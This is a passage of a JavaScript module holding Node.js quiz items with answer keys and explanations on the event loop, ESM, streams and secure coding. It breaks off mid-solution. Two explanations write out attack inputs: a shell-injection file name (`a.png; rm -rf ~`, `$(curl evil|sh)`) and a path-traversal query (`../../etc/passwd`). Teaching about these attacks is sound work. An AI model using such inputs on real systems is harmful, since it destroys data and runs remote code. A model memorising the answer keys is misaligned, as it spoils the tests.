// More node questions. Same shape as the core files; see server/content/README.md.
export default [
  // ───────────────────────── MCQ ─────────────────────────
  {
    id: 'node-threadpool-who',
    topic: 'node', type: 'mcq', difficulty: 2,
    title: 'Who uses the libuv threadpool?',
    prompt: 'Node\'s libuv threadpool (default size 4, tuned with `UV_THREADPOOL_SIZE`) runs some async work off the main thread. Which of these does **not** use it?',
    choices: [
      '`fs.readFile` on a local file',
      '`dns.lookup` for a hostname',
      'Reading from a TCP socket',
      '`crypto.pbkdf2` with a callback',
    ],
    answer: 2,
    explanation: 'Sockets use the OS readiness APIs (epoll/kqueue/IOCP) directly on the event loop thread: no thread needed. File system calls, `dns.lookup` (it calls blocking `getaddrinfo`), `zlib`, and CPU-heavy `crypto` functions (`pbkdf2`, `scrypt`, `randomBytes`) are pushed to the pool.',
    better: 'If 8 parallel `pbkdf2` calls take twice as long as 4, you have hit the pool limit. Raise `UV_THREADPOOL_SIZE` (set it before the pool is first used, e.g. in the environment, max 1024), but remember slow `dns.lookup` or `fs` calls can starve each other too. `dns.resolve*` does not use the pool.',
  },
  {
    id: 'node-regex-dos',
    topic: 'node', type: 'mcq', difficulty: 3,
    title: 'Regex that freezes the server',
    prompt: 'A signup endpoint validates names with `/^(\\w+\\s?)*$/.test(input)`. A 40-character input ending in `!` pins the CPU at 100% for seconds and all requests stall. Best fix?',
    choices: [
      'Wrap the test in a `try/catch` block',
      'Add the `g` flag so matching is cached',
      'Remove the nested quantifier and cap input length',
      'Run it inside an `async` function',
    ],
    answer: 2,
    explanation: '`(\\w+\\s?)*` can split the same text between the inner and outer loops in exponentially many ways. When the final `!` makes the match fail, the backtracking engine tries them all (ReDoS). Because the regex runs on the single JS thread, the whole event loop is blocked. Nothing about `try/catch`, flags or `async` changes that.',
    better: 'Write patterns without ambiguity (`/^[\\w ]+$/` accepts the same strings in linear time), validate length **before** running a regex on user input, and consider a linear-time engine such as `re2` for patterns you cannot control. Code-reading tip: a quantifier inside a group that is itself quantified, `(a+)+`, `(a|aa)*`, `(.*)*`, is the red flag.',
  },
  {
    id: 'node-json-parse-huge',
    topic: 'node', type: 'mcq', difficulty: 2,
    title: 'A 150 MB JSON upload',
    prompt: 'Clients POST a 150 MB JSON array of records. `JSON.parse(body)` takes about a second and during that time every other request stalls. Which change fixes the root cause?',
    choices: [
      'Put an `await` in front of `JSON.parse`',
      'Parse it inside a `setTimeout` callback',
      'Pass a reviver so parsing is lazy',
      'Stream NDJSON and parse it line by line',
    ],
    answer: 3,
    explanation: '`JSON.parse` is synchronous and runs to completion on the event loop thread, so its cost is proportional to payload size. `await` on a non-promise and `setTimeout` just move the block elsewhere, and a reviver is called **during** a full parse (it makes it slower). Splitting the payload into small units means each parse is tiny and the loop can serve others in between.',
    better: '```js\nimport readline from \'node:readline\';\nfor await (const line of readline.createInterface({ input: req })) {\n  handle(JSON.parse(line)); // small, bounded blocks\n}\n```\nAlso cap request size (`express.json({ limit: \'1mb\' })`) so one client can\'t pick the cost for you. Truly huge single documents: parse in a worker thread.',
  },
  {
    id: 'node-cluster-vs-workers',
    topic: 'node', type: 'mcq', difficulty: 2,
    title: 'Use all 8 cores for an HTTP API',
    prompt: 'A stateless API on one Node process saturates a single core under load. The machine has 8 cores. What is the standard first move?',
    choices: [
      'Run several processes (`cluster` or a process manager / containers) behind one port',
      'Create 8 `worker_threads` and have each one call `app.listen(3000)` on its own',
      'Switch every handler to `async` so Node will spread them over cores',
      'Set `UV_THREADPOOL_SIZE=8` so requests run on 8 threads',
    ],
    answer: 0,
    explanation: 'JavaScript for each Node instance runs on one thread, so you scale request handling by running more instances. `cluster` forks child processes that share the listening socket; containers or PM2 do the same job. Workers are meant for CPU tasks **inside** a process, `async` does not add parallelism, and the threadpool only serves fs/dns/crypto/zlib.',
    better: 'Rule of thumb: **scale throughput with processes, offload CPU spikes with worker threads, run foreign programs with `child_process`**. In containers, prefer one process per container and let the orchestrator scale replicas, with state in Redis or a DB rather than in memory.',
  },
  {
    id: 'node-maxlisteners-warning',
    topic: 'node', type: 'mcq', difficulty: 1,
    title: 'MaxListenersExceededWarning',
    prompt: 'Logs show `MaxListenersExceededWarning: Possible EventEmitter memory leak detected. 11 close listeners added`. What is the most likely cause?',
    choices: [
      'Listeners are added repeatedly but never removed',
      'The emitter fired the event more than 10 times',
      'Node has run out of file descriptors',
      'Too many different event names were used',
    ],
    answer: 0,
    explanation: 'Every `.on()` adds a new listener; unlike `.once()` it stays until you remove it. The warning fires when **one event name** on one emitter has more than `defaultMaxListeners` (10) listeners, which usually means code adds a listener per request/retry/loop without cleaning up.',
    better: 'Find who calls `.on` in a loop or handler, then use `.once()` or remove the listener with `.off()` when done (or pass an `AbortSignal` to `events.once` / `addEventListener`). Raising `setMaxListeners` only silences the warning; do it only when the number of listeners is bounded and intentional.',
  },
  {
    id: 'node-unhandled-rejection-default',
    topic: 'node', type: 'mcq', difficulty: 2,
    title: 'Forgotten await, modern Node',
    prompt: 'On Node 22, a function calls `saveAudit(event)` (returns a promise) without `await` or `.catch`, and the DB rejects. No `unhandledRejection` handler is registered. What happens?',
    choices: [
      'A warning is printed and the process keeps running',
      'The rejection is silently ignored',
      'Node retries the promise once and then continues',
      'The process crashes with a non-zero exit code',
    ],
    answer: 3,
    explanation: 'Since Node 15 the default `--unhandled-rejections` mode is `throw`: an unhandled rejection is raised as an uncaught exception, and if nothing handles that the process exits with code 1. Older tutorials that show only a warning describe Node 14 and earlier.',
    better: 'Treat floating promises as bugs: `await` them, `.catch` them deliberately, or use the `@typescript-eslint/no-floating-promises` rule so review does not rely on eyesight. Keep a `process.on(\'unhandledRejection\')` handler only to log and then shut down, not to continue as if nothing happened.',
  },
  {
    id: 'node-esm-dirname',
    topic: 'node', type: 'mcq', difficulty: 1,
    title: '__dirname is not defined',
    prompt: 'You renamed a script to `.mjs` (or set `"type": "module"`) and now `__dirname` throws `ReferenceError`. Which is the modern fix on Node 22+?',
    choices: [
      'Add `import "node:path/__dirname"` to the file',
      'Use `import.meta.dirname` (or `import.meta.filename`)',
      'Call `process.cwd()`, which is always the file location',
      'Set `NODE_OPTIONS=--dirname` before starting',
    ],
    answer: 1,
    explanation: '`__dirname` and `__filename` are CommonJS wrapper variables, not globals; ES modules do not get them. Since Node 20.11 / 21.2 `import.meta.dirname` and `import.meta.filename` provide the same values for `file:` modules. `process.cwd()` is where you launched node from, which differs from the file location whenever you start the script from another folder.',
    better: 'Older code does `path.dirname(fileURLToPath(import.meta.url))`; replace it with `import.meta.dirname`. Better still, resolve relative files with `new URL(\'./data.json\', import.meta.url)`, which works with `fs` functions and survives bundlers.',
  },
  {
    id: 'node-require-esm',
    topic: 'node', type: 'mcq', difficulty: 3,
    title: 'require() of an ES module',
    prompt: 'On Node 22.12+ a CommonJS file does `const lib = require("./lib.mjs")`. It works in most cases, but with one library it throws `ERR_REQUIRE_ASYNC_MODULE`. What is the reason?',
    choices: [
      'The library exports a default export only',
      'The ES module graph contains top-level `await`',
      'The library is larger than the module cache limit',
      'CommonJS cannot load files that end in `.mjs`',
    ],
    answer: 1,
    explanation: '`require()` is synchronous, so it can load an ES module only if the whole module graph can be evaluated synchronously. A module that uses top-level `await` (anywhere in its graph) is async and cannot be required; Node throws `ERR_REQUIRE_ASYNC_MODULE`. Default-only exports work (you get a namespace object with `default`).',
    better: 'In CJS, use `const lib = await import("./lib.mjs")` inside an async function when top-level `await` is involved. Library authors: keep top-level `await` out of published entry points so both `require` and `import` consumers work; export an async `init()` instead.',
  },
  {
    id: 'node-exports-field',
    topic: 'node', type: 'mcq', difficulty: 2,
    title: 'The "exports" field and deep imports',
    prompt: 'A dependency adds `"exports": { ".": "./dist/index.js" }` in its package.json. After the upgrade, `import x from "lib/dist/utils.js"` in your app fails. Why?',
    choices: [
      'The `"type"` field must be set to `"module"` first',
      'The package no longer ships that file in the tarball',
      'Subpaths not listed in `"exports"` are blocked from outside',
      'Deep imports only work when using `require`',
    ],
    answer: 2,
    explanation: 'Once `exports` exists it defines the package\'s entire public surface; anything not listed throws `ERR_PACKAGE_PATH_NOT_EXPORTED`, even if the file exists on disk. This lets authors hide internals and offer conditional entries (`"import"`, `"require"`, `"types"`).',
    better: 'Ask the maintainer to export the subpath (`"./utils": "./dist/utils.js"`) or import from the public entry. As an author, list every supported entry point and nothing else, and test with `npm pack` + install to catch missing files. Code-reading tip: when a dependency upgrade breaks an import, look at its `exports` first.',
  },
  {
    id: 'node-execfile-vs-exec',
    topic: 'node', type: 'mcq', difficulty: 2,
    title: 'Shelling out with user input',
    prompt: 'A service converts uploaded images with `exec(\\`convert ${name} out.png\\`)`, where `name` is the client-supplied file name. Which is the safest replacement?',
    choices: [
      '`exec` with the name wrapped in single quotes',
      '`execFile("convert", [name, "out.png"])`, no shell involved',
      '`exec` after replacing `;` characters in the name',
      '`spawn("convert " + name, { shell: true })`',
    ],
    answer: 1,
    explanation: '`exec` runs the string through `/bin/sh`, so a name like `a.png; rm -rf ~` or `$(curl evil|sh)` becomes shell syntax (command injection). `execFile` and `spawn` without a shell pass the arguments straight to the program as an array: no parsing, no injection. Quoting and character blacklists are easy to bypass; `shell: true` brings the shell back.',
    better: 'Default to `execFile`/`spawn` with an args array, never concatenate user data into a command string. Argument injection is still possible (a name starting with `-`), so use `--` before user-supplied args when the tool supports it, validate the name against an allowlist, and never use the client name as the on-disk name.',
  },
  {
    id: 'node-watch-env-file',
    topic: 'node', type: 'mcq', difficulty: 1,
    title: 'Dev server without nodemon and dotenv',
    prompt: 'You want auto-restart on file changes and `.env` loading using only Node 22+ itself, with no extra packages. Which command does that?',
    choices: [
      '`node --hot --dotenv app.js`',
      '`node --reload --env .env app.js`',
      '`node --watch --env-file=.env app.js`',
      '`node --live --load-env=.env app.js`',
    ],
    answer: 2,
    explanation: '`--watch` restarts the process when the entry file or its imported modules change, and `--env-file=<path>` loads `KEY=value` lines into `process.env` before your code runs. The other flags do not exist. (Use `--env-file-if-exists` when the file is optional.)',
    better: 'These replace `nodemon` and `dotenv` for most apps. Also built in: `node --test` (test runner), `node:sqlite` (embedded DB), and since 22.18 / 24 running `.ts` files directly via type stripping. Fewer dependencies means fewer supply-chain updates to review.',
  },
  {
    id: 'node-fetch-ok',
    topic: 'node', type: 'mcq', difficulty: 1,
    title: 'fetch() and a 500 response',
    prompt: 'In Node 22: `const data = await (await fetch(url)).json();` The API answers `500` with an HTML error page. What happens?',
    choices: [
      '`fetch` rejects with an `HTTPError` carrying the 500 status',
      '`fetch` resolves, then `.json()` rejects with a `SyntaxError`',
      '`fetch` resolves, `.json()` returns `undefined`',
      '`fetch` retries up to three times before failing',
    ],
    answer: 1,
    explanation: '`fetch` only rejects on **network-level** failures (DNS, connection reset, abort). Any HTTP status, including 404 or 500, resolves normally with `res.ok === false`. Parsing the HTML as JSON then throws a confusing `SyntaxError: Unexpected token <`, which hides the real problem.',
    better: '```js\nconst res = await fetch(url, { signal: AbortSignal.timeout(5000) });\nif (!res.ok) throw new Error(`GET ${url} -> ${res.status}`);\nconst data = await res.json();\n```\nAlways check `res.ok` and always pass a timeout signal: fetch has no short default timeout, so a stalled server can hang your request for minutes.',
  },
  {
    id: 'node-heap-leak-first-step',
    topic: 'node', type: 'mcq', difficulty: 3,
    title: 'Memory climbs until OOM',
    prompt: 'A Node service\'s heap grows steadily over hours until `FATAL ERROR: Reached heap limit` and a crash. What is the best first step to find the cause?',
    choices: [
      'Raise `--max-old-space-size` until crashes stop',
      'Call `global.gc()` on a timer to force collection',
      'Restart the service every night with cron',
      'Take heap snapshots over time and diff what is retained',
    ],
    answer: 3,
    explanation: 'Steady growth that survives garbage collection means something still references the objects (a growing Map/array cache, listeners never removed, closures, unbounded queues). Snapshots taken minutes apart (`--heapsnapshot-signal=SIGUSR2`, `v8.writeHeapSnapshot()`, or DevTools via `--inspect`) show **which constructors and retainer paths grew**. A bigger heap only delays the crash and `gc()` cannot free reachable objects.',
    better: 'In DevTools use the "Comparison" view between snapshots, sort by delta, and follow the retainers. Common culprits: module-level `Map` without eviction (use an LRU or `WeakMap`), `.on()` without `.off()`, and per-request data stored in globals. A heap limit is a safety net, not a fix: `--max-old-space-size` is in MB.',
  },
  {
    id: 'node-npm-ci',
    topic: 'node', type: 'mcq', difficulty: 1,
    title: 'npm ci or npm install in CI?',
    prompt: 'Your CI pipeline runs `npm install` and sometimes builds with newer dependency versions than your laptop. What is the better command, and why?',
    choices: [
      '`npm update`, because it adopts security fixes',
      '`npm install --force`, because it ignores stale caches',
      '`npm ci`, because it installs exactly what the lockfile says',
      '`npm prune`, because it removes extra packages',
    ],
    answer: 2,
    explanation: '`npm ci` deletes `node_modules`, installs strictly from `package-lock.json`, and **fails** if `package.json` and the lockfile disagree. `npm install` may resolve new in-range versions and rewrite the lockfile, so CI and local runs can differ (`^1.2.0` accepts any `1.x` at or above 1.2.0).',
    better: 'Commit the lockfile, use `npm ci` in CI and Docker builds, and update dependencies deliberately (`npm outdated`, then a PR). Reading a diff: a lockfile change with no `package.json` change usually means a transitive update; look at what moved.',
  },
  {
    id: 'node-type-stripping',
    topic: 'node', type: 'mcq', difficulty: 3,
    title: 'Running TypeScript with plain node',
    prompt: 'On a Node release with type stripping enabled by default, `node server.ts` runs your file. Which of your files will still fail?',
    choices: [
      'One that uses `interface` and `type` aliases',
      'One that annotates parameters like `(a: number)`',
      'One that uses `import type { User }`',
      'One that declares an `enum` with runtime values',
    ],
    answer: 3,
    explanation: 'Type stripping only **erases** type syntax (replacing it with whitespace); it does not rewrite code. Features that need to generate JavaScript, such as `enum`, `namespace` with values, and parameter properties, are not supported unless you pass `--experimental-transform-types`. Imports also need real file extensions (`./user.ts`), and there is no type checking.',
    better: 'Keep `tsc --noEmit` in CI for type checks and use `erasableSyntaxOnly` in tsconfig so the compiler flags non-erasable syntax early. Replace enums with `as const` objects: `const Role = { Admin: \'admin\' } as const;`.',
  },

  // ───────────────────────── DIFF ─────────────────────────
  {
    id: 'node-diff-readfilesync-handler',
    topic: 'node', type: 'diff', difficulty: 1,
    title: 'PR: "remove await, simpler code"',
    prompt: 'What does this change break in production?',
    diff: `--- a/src/routes/config.js
+++ b/src/routes/config.js
@@ -4,8 +4,8 @@ import fs from 'node:fs';
 const CONFIG_PATH = '/etc/app/tenants.json';

-app.get('/config', async (req, res) => {
-  const raw = await fs.promises.readFile(CONFIG_PATH, 'utf8');
+app.get('/config', (req, res) => {
+  const raw = fs.readFileSync(CONFIG_PATH, 'utf8');
   res.type('json').send(raw);
 });`,
    choices: [
      'Every request stalls while the disk read runs',
      'The response is now a Buffer instead of text',
      '`res.type("json")` stops working in sync handlers',
      'Express will call the handler twice per request',
    ],
    answer: 0,
    explanation: '`readFileSync` blocks the single JS thread until the OS returns the data. On a slow or contended disk (network volume, busy container) every other request, timer and health check waits. The async version hands the read to the threadpool and lets the loop keep serving.',
    better: 'Sync `fs` calls are fine at **startup** (reading config once) but a smell inside request handlers. Better: read once at boot or cache it, and use `fs.promises` when it must happen per request. Review heuristic: grep a diff for `Sync(` and check whether the call is on the hot path.',
  },
  {
    id: 'node-diff-path-traversal',
    topic: 'node', type: 'diff', difficulty: 2,
    title: 'PR: "allow nested folders in downloads"',
    prompt: 'What is the security problem in this change?',
    diff: `--- a/src/routes/files.js
+++ b/src/routes/files.js
@@ -6,7 +6,7 @@ const PUBLIC_DIR = path.resolve('uploads');

 app.get('/download', (req, res) => {
-  const file = path.join(PUBLIC_DIR, path.basename(req.query.file));
+  const file = path.join(PUBLIC_DIR, req.query.file);
   res.sendFile(file);
 });`,
    choices: [
      '`path.join` produces Windows paths on Linux servers',
      '`res.sendFile` refuses every file inside nested folders',
      'Query strings are limited to 255 bytes, truncating paths',
      '`?file=../../etc/passwd` escapes the uploads folder',
    ],
    answer: 3,
    explanation: '`path.join` just normalises: `uploads/../../etc/passwd` becomes `/etc/passwd`. `path.basename` used to strip any directory part; removing it lets `..` segments climb out of `PUBLIC_DIR` and read arbitrary files (path traversal).',
    better: 'To allow subfolders safely, resolve and then verify containment:\n```js\nconst full = path.resolve(PUBLIC_DIR, req.query.file);\nif (!full.startsWith(PUBLIC_DIR + path.sep)) return res.sendStatus(403);\n```\nor use `res.sendFile(name, { root: PUBLIC_DIR })`, which rejects traversal. Check symlinks with `fs.realpath` if users can create them.',
  },
  {
    id: 'node-diff-sigterm-exit',
    topic: 'node', type: 'diff', difficulty: 2,
    title: 'PR: "make shutdown faster"',
    prompt: 'The service runs in Kubernetes and gets `SIGTERM` on every deploy. What does this change cause?',
    diff: `--- a/src/index.js
+++ b/src/index.js
@@ -41,8 +41,8 @@ const server = app.listen(PORT);

 process.on('SIGTERM', () => {
-  server.close(() => process.exit(0));
+  db.close();
+  process.exit(0);
 });`,
    choices: [
      'The signal is ignored and the pod is killed after 30s',
      'In-flight requests are cut off during every deploy',
      'The server keeps accepting new connections forever',
      'The handler runs once per open socket, not once',
    ],
    answer: 1,
    explanation: '`server.close()` stops accepting new connections and calls back when current ones finish. Replacing it with an immediate `process.exit(0)` terminates the process mid-response, dropping requests that were being served, and closing the DB first makes handlers that are still running fail.',
    better: 'Graceful pattern: on SIGTERM stop accepting (`server.close`), let in-flight work drain, then close DB/queues, then exit; add a safety timer (`setTimeout(() => process.exit(1), 10_000).unref()`). Also make readiness probes fail first so the load balancer stops sending traffic.',
  },
  {
    id: 'node-diff-listener-per-request',
    topic: 'node', type: 'diff', difficulty: 2,
    title: 'PR: "live order feed over SSE"',
    prompt: 'This ships and runs for a week. What goes wrong?',
    diff: `--- a/src/routes/feed.js
+++ b/src/routes/feed.js
@@ -9,6 +9,10 @@ export const bus = new EventEmitter();
 app.get('/feed', (req, res) => {
   res.set('Content-Type', 'text/event-stream');
   res.flushHeaders();
+  bus.on('order:created', (order) => {
+    res.write(\`data: \${JSON.stringify(order)}\\n\\n\`);
+  });
 });`,
    choices: [
      'Orders are delivered to only the first client',
      'Each connection adds a listener that is never removed',
      'EventEmitter delivers events asynchronously, so some are lost',
      '`res.write` cannot be called after `flushHeaders`',
    ],
    answer: 1,
    explanation: 'The listener closes over `res` and lives on the shared `bus` forever. After a client disconnects the listener stays: memory grows with every connection, the emitter logs `MaxListenersExceededWarning` after 10, and every order is written to dead sockets.',
    better: '```js\nconst send = (o) => res.write(`data: ${JSON.stringify(o)}\\n\\n`);\nbus.on(\'order:created\', send);\nreq.on(\'close\', () => bus.off(\'order:created\', send));\n```\nCode-reading tip: for every `.on(`/`addEventListener(` inside a request handler, find the matching `.off(`/`close` cleanup in the same diff.',
  },
  {
    id: 'node-diff-promise-all-unbounded',
    topic: 'node', type: 'diff', difficulty: 2,
    title: 'PR: "send emails in parallel for speed"',
    prompt: '`ids` can hold 50,000 users. What is the main risk of this change?',
    diff: `--- a/src/jobs/digest.js
+++ b/src/jobs/digest.js
@@ -12,8 +12,6 @@ export async function sendDigests(ids) {
-  for (const id of ids) {
-    await sendEmail(id);
-  }
+  await Promise.all(ids.map((id) => sendEmail(id)));
 }`,
    choices: [
      'It starts all 50,000 sends at once with no limit',
      '`Promise.all` runs the sends one after another anyway',
      'The emails go out in random order, so it is a bug',
      '`ids.map` cannot return promises, only plain values',
    ],
    answer: 0,
    explanation: '`map` calls `sendEmail` for every id immediately, so 50k requests start at once: socket exhaustion, provider rate limits (429), memory spikes, and one failure rejects `Promise.all` while the rest keep running unobserved. The old loop was slow but bounded.',
    better: 'Use bounded concurrency: process in chunks or a small pool (`p-limit`, or a worker loop pulling from a shared iterator with 5-10 workers). Pick the limit from what the downstream can take. Use `Promise.allSettled` if one failure should not hide the others.',
  },
  {
    id: 'node-diff-als-global',
    topic: 'node', type: 'diff', difficulty: 3,
    title: 'PR: "drop AsyncLocalStorage, too magical"',
    prompt: 'What is wrong with this replacement under real traffic?',
    diff: `--- a/src/context.js
+++ b/src/context.js
@@ -1,9 +1,8 @@
-import { AsyncLocalStorage } from 'node:async_hooks';
-const als = new AsyncLocalStorage();
-export const withRequest = (req, res, next) => als.run({ reqId: req.id }, next);
-export const reqId = () => als.getStore()?.reqId;
+let currentReqId;
+export const withRequest = (req, res, next) => { currentReqId = req.id; next(); };
+export const reqId = () => currentReqId;`,
    choices: [
      'Module-level variables are reset after each import',
      'Express middleware cannot export plain functions',
      'Concurrent requests overwrite each other\'s id',
      'It only works with CommonJS, not ES modules',
    ],
    answer: 2,
    explanation: 'Node handles many requests interleaved on one thread. After any `await`, another request may have set `currentReqId`, so logs and audit records get the wrong id. `AsyncLocalStorage` keeps a store that follows each async call chain, so each request sees its own value.',
    better: 'Use `AsyncLocalStorage` (stable, fast in current Node) for request-scoped data like request id, user, or transaction handle, and read it via a helper like `reqId()`. Red flag in review: any **mutable module-level variable** written in a request path is shared by all requests.',
  },
  {
    id: 'node-diff-uncaught-swallow',
    topic: 'node', type: 'diff', difficulty: 3,
    title: 'PR: "stop the random crashes"',
    prompt: 'The team added this after a few production crashes. What is the main problem?',
    diff: `--- a/src/index.js
+++ b/src/index.js
@@ -60,3 +60,7 @@ const server = app.listen(PORT);
+process.on('uncaughtException', (err) => {
+  logger.error({ err }, 'uncaught');
+});
+process.on('unhandledRejection', (err) => {
+  logger.error({ err }, 'unhandled');
+});`,
    choices: [
      'Handlers for these events can only be added once per file',
      'Logging inside the handler throws and crashes anyway',
       'The process continues in an unknown, possibly corrupt state',
      'Express no longer sends 500 responses to clients',
    ],
    answer: 2,
    explanation: 'After an uncaught exception, invariants may be broken: half-finished writes, locks never released, sockets left open. Node documents these events as a last chance to log and clean up, **not** to resume. Swallowing them turns a loud crash (restarted by the supervisor) into silent misbehaviour.',
    better: '```js\nprocess.on(\'uncaughtException\', (err) => {\n  logger.fatal({ err });\n  process.exit(1); // let systemd/k8s restart a clean process\n});\n```\nFix the root cause (unawaited promise, missing `error` listener) and rely on health checks plus restarts. A catch-all that only logs is a code smell.',
  },

  // ───────────────────────── OUTPUT ─────────────────────────
  {
    id: 'node-out-io-immediate',
    topic: 'node', type: 'output', difficulty: 3,
    title: 'timeout vs immediate inside an I/O callback',
    prompt: 'This runs as **CommonJS** (`node script.cjs`). What is printed? Give the three words in order, space-separated.',
    lang: 'js',
    code: `const fs = require('node:fs');
fs.readFile(__filename, () => {
  setTimeout(() => console.log('timeout'), 0);
  setImmediate(() => console.log('immediate'));
  process.nextTick(() => console.log('tick'));
});`,
    answer: 'tick immediate timeout',
    accept: ['tick, immediate, timeout'],
    explanation: 'The callback runs in the **poll** phase. When it returns, the nextTick queue drains first, then the loop moves to the **check** phase (`setImmediate`) before it wraps around to **timers**. So inside an I/O callback `setImmediate` always beats `setTimeout(0)`.',
    better: 'From the main module the order of `setTimeout(0)` vs `setImmediate` is **not** guaranteed (it depends on process speed), so never rely on it. Use `setImmediate` when you want "after pending I/O", `queueMicrotask` for "right after this sync code".',
  },
  {
    id: 'node-out-async-order',
    topic: 'node', type: 'output', difficulty: 2,
    title: 'async function, tick, and promise',
    prompt: 'Run as **CommonJS** (`node script.cjs`). What is printed, in order (space-separated)?',
    lang: 'js',
    code: `async function a() {
  console.log('a1');
  await null;
  console.log('a2');
}
a();
Promise.resolve().then(() => console.log('p'));
process.nextTick(() => console.log('tick'));
console.log('sync');`,
    answer: 'a1 sync tick a2 p',
    accept: ['a1, sync, tick, a2, p'],
    explanation: 'An `async` function runs synchronously up to its first `await` (`a1`). `await null` queues the continuation as a microtask **before** `.then(...)` queues its callback, so `a2` precedes `p`. In CommonJS, after the main script, the nextTick queue drains before the promise microtasks, so `tick` comes before both.',
    better: 'Mental model: sync code first, then `process.nextTick` queue, then promise microtasks in the order they were queued, then event-loop phases. If your logic needs a specific interleaving, restructure with explicit `await`s instead of depending on queue order.',
  },
  {
    id: 'node-out-emitter-snapshot',
    topic: 'node', type: 'output', difficulty: 3,
    title: 'EventEmitter: once, off during emit',
    prompt: 'Run as **CommonJS**. What does it print? Answer as space-separated tokens, in order (the `true`/`false` values are the `console.log` of `emit`).',
    lang: 'js',
    code: `const { EventEmitter } = require('node:events');
const e = new EventEmitter();
function b() { console.log('b'); }
e.once('x', () => console.log('once'));
e.on('x', function a() { console.log('a'); e.off('x', b); });
e.on('x', b);
console.log(e.emit('x'));
console.log(e.emit('x'));
console.log(e.emit('y'));`,
    answer: 'once a b true a true false',
    accept: ['once, a, b, true, a, true, false'],
    explanation: '`emit` iterates over a **copy** of the listener array, so `b` still runs in the first emit even though `a` removed it. The `once` listener is removed before it is called. Second emit: only `a` remains (b is gone), returns `true`. `emit` returns whether any listener existed, so the unknown event `y` gives `false`.',
    better: 'Don\'t mutate listeners inside handlers and expect it to affect the current emit. Use the return value of `emit` for diagnosis, e.g. `emit("error")` with no listener **throws** rather than returning false. Reading tip: `once` = "on + off before call".',
  },
  {
    id: 'node-out-readable-from',
    topic: 'node', type: 'output', difficulty: 3,
    title: 'Readable.from with a string',
    prompt: 'Run as an **ES module** (`.mjs`). How many chunks does each loop collect? Answer three numbers, space-separated.',
    lang: 'js',
    code: `import { Readable } from 'node:stream';
const count = async (r) => { let n = 0; for await (const _ of r) n++; return n; };
console.log(
  await count(Readable.from('hello')),
  await count(Readable.from(['he', 'llo'])),
  await count(Readable.from(Buffer.from('hey'))),
);`,
    answer: '1 2 1',
    accept: ['1, 2, 1'],
    explanation: '`Readable.from(iterable)` emits one chunk per item. Strings and Buffers are special-cased: they are **not** iterated character by character, they become a single chunk. An array of two strings produces two chunks.',
    better: 'Chunk boundaries are arbitrary in byte streams: never assume one chunk equals one message or line (a multi-byte character can even be split). Use `readline` or a line-splitting Transform for text, and `Readable.from(asyncGenerator)` to turn any producer into a stream with backpressure for free.',
  },
  {
    id: 'node-out-buffer-views',
    topic: 'node', type: 'output', difficulty: 2,
    title: 'Buffer length, views and copies',
    prompt: 'Run as **CommonJS**. What is printed? Give the five values in order, space-separated.',
    lang: 'js',
    code: `const a = Buffer.from('héy');
const view = a.subarray(0, 2);
view[0] = 0x48;
const copy = Buffer.from(a);
copy[0] = 0x58;
console.log(a.length, a.toString(), view.length, a.toString().length, a.toString('hex'));`,
    answer: '4 Héy 2 3 48c3a979',
    explanation: '`é` takes **2 bytes** in UTF-8 (`c3 a9`), so the buffer has 4 bytes but the string has 3 characters. `subarray` returns a **view** over the same memory: writing `0x48` ("H") through it changed `a` as well. `Buffer.from(buffer)` makes a **copy**, so writing `copy[0]` did not affect `a`.',
    better: 'Use `Buffer.byteLength(str)` for sizes (not `.length`) when setting Content-Length or limits. Remember `slice`/`subarray` share memory: copy with `Buffer.from(buf)` or `structuredClone` if you will mutate or keep it, since a tiny view can keep a huge pooled buffer alive.',
  },
  {
    id: 'node-out-emitter-error',
    topic: 'node', type: 'output', difficulty: 2,
    title: 'Emitting "error" without a listener',
    prompt: 'Run as **CommonJS**. What is printed? Answer as space-separated tokens, in order.',
    lang: 'js',
    code: `const { EventEmitter } = require('node:events');
const e = new EventEmitter();
try {
  e.emit('error', new Error('boom'));
  console.log('after');
} catch (err) {
  console.log('caught', err.message);
}
e.on('error', (err) => console.log('handled', err.message));
console.log(e.emit('error', new Error('again')));`,
    answer: 'caught boom handled again true',
    accept: ['caught boom, handled again, true'],
    explanation: '`error` is special: if nobody listens, `emit("error", err)` **throws** `err` synchronously (so `after` is never printed). Once a listener exists the error is delivered and `emit` returns `true`.',
    better: 'The same rule is why a stream or socket with no `error` listener crashes the whole process with an uncaught exception. Attach `error` handlers (or use `pipeline`/`events.once`, which do it for you) on every emitter you create or receive.',
  },
  {
    id: 'node-out-esm-order-als',
    topic: 'node', type: 'output', difficulty: 3,
    title: 'AsyncLocalStorage across awaits and timers',
    prompt: 'Run as an **ES module** (`.mjs`). What is printed? Answer as space-separated tokens, in order (value `undefined` is printed literally).',
    lang: 'js',
    code: `import { AsyncLocalStorage } from 'node:async_hooks';
const als = new AsyncLocalStorage();
const log = (m) => console.log(m, als.getStore());

als.run('A', async () => {
  await null;
  log('1');
  setTimeout(() => log('2'), 0);
});
als.run('B', () => { setTimeout(() => log('3'), 0); });
log('4');`,
    answer: '4 undefined 1 A 3 B 2 A',
    accept: ['4 undefined, 1 A, 3 B, 2 A'],
    explanation: '`log("4")` runs outside any `run`, so the store is `undefined`. The `await` continuation (microtask) runs before timers and still sees `A`. Timer `3` was scheduled first (synchronously), then timer `2` (after the await), so `3 B` fires before `2 A`. Each callback keeps the store of the context that **created** it.',
    better: 'That "store follows the async chain" property is why `AsyncLocalStorage` is right for request ids, tracing and per-request DB transactions. Cost to know: lost context happens with some non-promise libraries and thread pools; bind with `AsyncResource` if you build your own queue.',
  },

  // ───────────────────────── CODE ─────────────────────────
  {
    id: 'node-code-pmap-limit',
    topic: 'node', type: 'code', difficulty: 2, lang: 'js',
    title: 'Concurrency-limited map',
    prompt: 'Write `pMap(items, fn, limit)` that calls the async `fn(item, index)` for every item with **at most `limit` calls running at once**, and resolves with the results **in input order**. If any call rejects, the returned promise rejects.',
    starter: `async function pMap(items, fn, limit) {
  // your code
  return Promise.all(items.map((x, i) => fn(x, i)));
}`,
    tests: [
      { label: 'keeps input order', expr: `await pMap([30, 5, 15], async (ms) => { await sleep(ms); return ms; }, 2)`, expected: [30, 5, 15] },
      { label: 'never exceeds the limit', expr: `await (async () => { let cur = 0, max = 0; const r = await pMap([1, 2, 3, 4, 5], async (x) => { cur++; max = Math.max(max, cur); await sleep(10); cur--; return x * 2; }, 2); return { r, max }; })()`, expected: { r: [2, 4, 6, 8, 10], max: 2 } },
      { label: 'empty input', expr: `await pMap([], async (x) => x, 3)`, expected: [] },
      { label: 'rejection propagates', expr: `await pMap([1, 2, 3], async (x) => { if (x === 2) throw new Error('bad'); return x; }, 2).catch((e) => e.message)`, expected: 'bad' },
    ],
    solution: `async function pMap(items, fn, limit) {
  const results = new Array(items.length);
  let next = 0;
